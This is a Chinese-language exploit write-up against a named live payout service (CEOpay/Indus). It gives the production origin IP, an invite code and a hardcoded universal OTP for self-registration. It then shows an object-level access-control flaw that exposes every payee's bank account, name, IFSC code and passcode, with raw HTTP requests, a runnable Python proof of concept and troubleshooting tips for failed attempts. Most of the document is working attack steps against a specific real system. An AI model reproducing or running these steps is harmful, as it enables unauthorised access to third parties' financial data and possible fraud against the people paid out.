# CEOpay / Indus 代付（payout）域对象级访问控制验证

## 0. 结论
`GET /app/payout/tasks` 与 `GET /app/payout/orders/{orderUuid}` 对任意自注册 `APP_USER` 无归属 / 资质校验：
B 号（从未领取任务、与订单无任何关联）可直接读到全平台代付任务的**收款银行卡号、户名、IFSC、passcode、金额**。

## 1. 前置条件
1. 生产 Java 后端在线（本例源站 `http://35.154.115.247:80`，`Host: web.ceopay.site`）。
2. 零成本会话 —— 自注册即可，无需真实短信：
```http
POST /app/auth/register HTTP/1.1
Host: web.ceopay.site
Content-Type: application/json

{"phone":"<随机8位>","username":"<随机名>","password":"<自定口令>","inviteCode":"CEO2026","code":"131415"}
```
```http
HTTP/1.1 200 OK
Content-Length: 916

{"code":200,...,"data":{"accessToken":"eyJhbGciOiJIUzI1NiJ9...","refreshToken":"..."}}
```
> `code=131415` 是该系硬编码万能 OTP，不需要先调 `/app/auth/sms/send`。

3. 直连源站：`curl --noproxy '*'` 或 `requests(trust_env=False)`；经 CF 亦可但响应可能被边缘处理。

## 2. 基线与差分校准（必须先做，否则会把"通配返回"当结论）

| 请求 | 期望响应 | 含义 |
|---|---|---|
| 无 token `GET /app/payout/tasks` | `200 / 63B` `{"code":401,"message":"Unauthorized"}` | 鉴权生效 |
| 不存在 uuid `GET /app/payout/orders/00000000-0000-4000-8000-000000000000` | `200 / 79B` `{"code":3001,"message":"Order not found"}` | 按主键查库，有明确 not-found |
| 不存在路由 `GET /app/nonexistent-zz` | `200 / 85B` `{"code":5000,...}` | 全局异常兜底 |

三态字节可分，才能证明后面的 507B 是**真实命中**。

## 3. 主判据

### ① 任务池对任意 APP_USER 全量可见
```http
GET /app/payout/tasks HTTP/1.1
Host: web.ceopay.site
Authorization: Bearer <B 的 accessToken>
```
```http
HTTP/1.1 200 OK
Content-Length: 5583

{"code":200,"data":[{"orderUuid":"<uuid>","code":"<code>","amount":22500,
  "commission":675,"totalCredit":23175,"createdAt":"..."} ×20]}
```
- 与老账号 A 的同一请求返回**逐字节相同** ⇒ 这是全平台池，不是"我的任务"。
- `?userId=12`、`?workerId=12`、`?status=`、`?all=true` 全被忽略；仅 `page` / `pageSize` 生效（page=2 → 5025B/18 条，pageSize=5 → 1442B/5 条）。

### ② 池中他人订单详情
```http
GET /app/payout/orders/<池内他人 orderUuid> HTTP/1.1
Host: web.ceopay.site
Authorization: Bearer <B 的 accessToken>
```
```http
HTTP/1.1 200 OK
Content-Length: 507

{"code":200,"message":"success","data":{
  "uuid":"<orderUuid>","orderNo":"P...","code":"<code>",
  "passcode":"<已脱敏>","amount":22500,"commission":675,"totalCredit":23175,
  "payeeAccount":"<收款卡号,已脱敏>","payeeName":"<收款人,已脱敏>",
  "payeeIfsc":"<IFSC,已脱敏>","bank":"imps","type":"Bank-INR","status":"W","utr":null}}
```
判据：B 既非该单领取者、也无任何关联，仍拿到收款资金要素 ⇒ 对象级归属校验缺失成立。

## 4. Python 最小复现
```python
import http.client, json

HOST, VH, PORT = "<ORIGIN_IP>", "web.<domain>", 80

def req(method, path, token=None, body=None):
    c = http.client.HTTPConnection(HOST, PORT, timeout=20)
    h = {"Host": VH, "Content-Type": "application/json"}
    if token:
        h["Authorization"] = "Bearer " + token
    c.request(method, path, body=json.dumps(body) if body else None, headers=h)
    r = c.getresponse()
    return r.status, r.read().decode("utf-8", "replace")

# 1) 自注册拿 B 号
_, b = req("POST", "/app/auth/register", body={
    "phone": "<随机8位>", "username": "<随机名>", "password": "<自定口令>",
    "inviteCode": "CEO2026", "code": "131415"})
tk = json.loads(b)["data"]["accessToken"]

# 2) 基线
assert '"code":401' in req("GET", "/app/payout/tasks")[1]
assert '"code":3001' in req("GET", "/app/payout/orders/00000000-0000-4000-8000-000000000000", tk)[1]

# 3) 池子 + 他人订单详情
_, tasks = req("GET", "/app/payout/tasks", tk)
uuid = json.loads(tasks)["data"][0]["orderUuid"]
code, detail = req("GET", f"/app/payout/orders/{uuid}", tk)
d = json.loads(detail)["data"]
assert d.get("payeeAccount"), "归属校验存在，本手法不成立"
print(uuid, d["payeeAccount"][:4] + "****", d["bank"], d["status"])
```

## 5. 阴性 / 边界（如实，别夸大）
- 子资源 `GET /app/payout/orders/{uuid}/{screenshot,utr,info}` 全部 `200 / 85B code:5000`（与不存在路由同形，不可区分）⇒ **不能宣称它们存在**；前端这些是 POST 上传/提交方法，GET 不在其方法空间。
- 商户语义字段（`merchantId/apiKey/secretKey/callbackUrl/orderCallback`）在 `/app/*` 读面 grep 零命中；`/assets/merchant-*.js` 只含字段名无值 ⇒ 读面拿不到真实商户 AK/SK。
- 本轮**未执行任何写操作**（`/utr`、`/cancel` 未重放），未升级为资金劫持 / 提现改单。
- 定 high 的依据：收款卡号 + 户名 + IFSC + passcode 是印度 UPI/IMPS 代付的可用资金指令要素，泄露后可冒充收款方、社工、伪造到账凭证；且 tasks 池的 `orderUuid` 是写接口的唯一标识，等于给出完整对象清单。

## 6. 常见失败原因
| 现象 | 原因 |
|---|---|
| `200/63B code:401` | 没带 token / token 过期 |
| `200/85B code:5000` | 打到不存在的路径，或打到 CF 边缘被改写；换源站直连 |
| `tasks` 返回空数组 | 后端维护期或无在途任务；换时间窗重试 |
| `orders` 恒 `3001` | uuid 来自缓存/其他环境；用当次 `tasks` 返回的 uuid |
| `502 / 000 / TLS EOF` | 走了代理；`--noproxy '*'` |

## 7. 相关条目
同系认证面：`/app/auth/sms/login` 万能 OTP 131415、`/app/auth/reset-password` 静默改密、`/ui-preview` 零鉴权协作子系统（各自独立成条）。

## 8. 检索词
ceopay、Indus、代付、payout、tasks、orders、orderUuid、IDOR、对象级访问控制、payeeAccount、payeeName、payeeIfsc、passcode、银行卡、APP_USER、自注册、inviteCode、131415、万能 OTP、资金链路